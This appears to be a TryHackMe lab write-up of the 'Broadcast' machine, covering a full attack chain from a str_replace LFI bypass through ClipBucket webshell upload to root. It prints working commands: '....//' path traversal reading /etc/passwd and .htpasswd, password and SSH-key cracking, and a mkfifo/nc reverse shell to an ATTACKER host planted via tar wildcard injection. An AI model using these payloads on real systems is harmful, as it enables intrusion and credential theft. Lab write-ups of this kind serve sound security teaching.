---
title: "Broadcast"
author_handle: "VulnNet"
date: 2026-10-23
platform: "TryHackMe"
difficulty: "Medium"
time: "~2 h"
---

**Chain:** LFI via a weak `str_replace` filter → `.htpasswd` creds → ClipBucket authenticated RCE → reverse shell as `www-data` → SSH key from a world-readable backup → root via a tar-wildcard cron job.

## Recon

```bash
nmap -sC -sV broadcast.vulnnet.thm   # only 22 (SSH) and 80 (HTTP), nothing unusual
```

Proxying the site through Burp surfaced a hidden page pointing at `broadcast.vulnnet.thm`, and another page had this in its JS:

```
n.p = "http://vulnnet.thm/index.php?referer="
```

A `referer` parameter feeding straight into a page is a classic LFI smell.

## Local file inclusion

Pull the source of `index.php` through a PHP filter wrapper:

```bash
curl "http://vulnnet.thm/index.php?referer=php://filter/convert.base64-encode/resource=index.php"
```

Base64-decoded, the include logic is:

```php
<?php
$file = $_GET['referer'];
$filter = str_replace('../','',$file);   // strips "../" ONCE, non-recursively
include($filter);
?>
```

`str_replace` runs a single non-recursive pass, so `....//` collapses to `../` after the inner `../` is removed. That bypasses the filter:

```bash
curl "http://vulnnet.thm/index.php?referer=....//....//....//....//....//etc/passwd"   # read /etc/passwd
```

`/etc/passwd` showed one human account: UID 1000, `/bin/bash` shell — a server-management user.

Most LFI targets returned nothing, but the Apache htpasswd file did:

```bash
curl "http://vulnnet.thm/index.php?referer=....//....//....//....//etc/apache2/.htpasswd"
```

```
developers:$apr1$ntOz2ERF$Sd6FT8YVTValWjL7bJv0P0
```

Crack it with rockyou:

```bash
echo 'developers:$apr1$ntOz2ERF$Sd6FT8YVTValWjL7bJv0P0' > hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

```
developers:9972761drmfsls
```

## ClipBucket RCE

Those creds log into `broadcast.vulnnet.thm` — a ClipBucket install. Grab the config to confirm the version:

```bash
curl -u developers:9972761drmfsls http://broadcast.vulnnet.thm/application/core/clipbucket.conf.php
```

ClipBucket is below 4.0, so searchsploit has a matching chain:

```bash
searchsploit clipbucket
# ClipBucket < 4.0.0 - Release 4902 - Command Injection / File Upload / SQL Injection
```

The file-upload half drops a PHP webshell through `photo_uploader.php`:

![Uploading the webshell through ClipBucket's photo_uploader](/img/writeups/broadcast/clipbucket-upload.png)

Confirm it executes:

```bash
curl -u developers:9972761drmfsls "http://broadcast.vulnnet.thm/files/photos/2026/10/23/1792722541a342b1.php?cmd=id"
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

## Foothold

Start a listener, then fire a reverse shell through the webshell's `cmd` parameter:

```bash
nc -lvnp 4444
```

![Triggering the reverse shell through the uploaded webshell](/img/writeups/broadcast/reverse-shell.png)

## Privesc — www-data to server-management

A cron job runs a backup script I can't edit:

```bash
cat /etc/crontab   # points at /var/opt/backupsrv.sh
```

But the backups it produces are readable, and one holds an SSH key:

```bash
ls -la /var/backups/          # ssh-backup.tar.gz
cp /var/backups/ssh-backup.tar.gz /tmp/
cd /tmp && tar xzf ssh-backup.tar.gz   # extracts id_rsa
```

Crack the key's passphrase:

```bash
ssh2john id_rsa > id_rsa.hash
john --wordlist=/usr/share/wordlists/rockyou.txt id_rsa.hash
john --show id_rsa.hash        # oneTWO3gOyac
```

```bash
ssh -i id_rsa server_management@TARGET   # passphrase: oneTWO3gOyac
```

## Root — tar wildcard injection

`/var/opt/backupsrv.sh` backs up the Documents folder with `tar czf ... *`. Because the `*` expands inside that directory, filenames become tar arguments. Plant two filenames that tar reads as checkpoint flags, so tar runs a command for me when the root cron job fires:

```bash
cd /home/server-management/Documents    # the dir where tar's * expands
echo 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ATTACKER 5555 >/tmp/f' > shell.sh   # reverse-shell payload
touch -- '--checkpoint=1'                        # make tar fire a checkpoint after 1 record
touch -- '--checkpoint-action=exec=sh shell.sh'  # make tar exec shell.sh at that checkpoint
```

Catch it:

```bash
nc -lvnp 5555   # root shell when the cron job next runs
```

## Lessons

- `str_replace('../','', ...)` is not a path filter — a single non-recursive pass dies to `....//`.
- Readable backups are credentials. An SSH key in `/var/backups` is game over if the account is reused.
- Any root script doing `tar ... *` in a writable directory is a wildcard-injection root in two `touch` commands.
